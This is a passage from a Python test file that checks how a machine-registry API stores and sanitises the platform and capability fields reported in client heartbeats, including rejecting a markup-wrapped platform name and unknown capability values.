    assert r.status_code == 400 and "repo must be one of" in r.json()["detail"], r.text


async def test_a_machine_says_its_system_and_whether_it_offers_sessions(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    """axor-wrap on native Windows runs the jobs, not remote sessions: the
    console reads it here. An older axor-wrap never says: null, sessions."""
    me, key = await _developer(client, priv, "ada")
    await _machine(client, key)
    (machine,) = (await client.get("/v1/machines", headers=me)).json()["machines"]
    assert machine["platform"] is None and machine["capabilities"] is None
    r = await client.post("/v1/machines/heartbeat", headers=key, json={
        "machine_id": "m-laptop", "host": "laptop", "agents": ["claude-code"],
        "platform": "Windows", "capabilities": []})
    assert r.status_code == 200, r.text
    (machine,) = (await client.get("/v1/machines", headers=me)).json()["machines"]
    assert machine["platform"] == "windows" and machine["capabilities"] == []
    r = await client.post("/v1/machines/heartbeat", headers=key, json={
        "machine_id": "m-laptop", "host": "laptop", "agents": ["claude-code"],
        "platform": "<b>linux</b>", "capabilities": ["remote_sessions", "root_shell", 7]})
    assert r.status_code == 200, r.text
    (machine,) = (await client.get("/v1/machines", headers=me)).json()["machines"]
    assert machine["platform"] is None and machine["capabilities"] == ["remote_sessions"]
    # a tree's attempts each in a worktree: what New tree run says of the laptop
    r = await client.post("/v1/machines/heartbeat", headers=key, json={
        "machine_id": "m-laptop", "host": "laptop", "agents": ["claude-code"],
        "platform": "linux", "capabilities": ["tree_worktrees", "remote_sessions"]})
    assert r.status_code == 200, r.text
    (machine,) = (await client.get("/v1/machines", headers=me)).json()["machines"]
    assert machine["capabilities"] == ["remote_sessions", "tree_worktrees"]
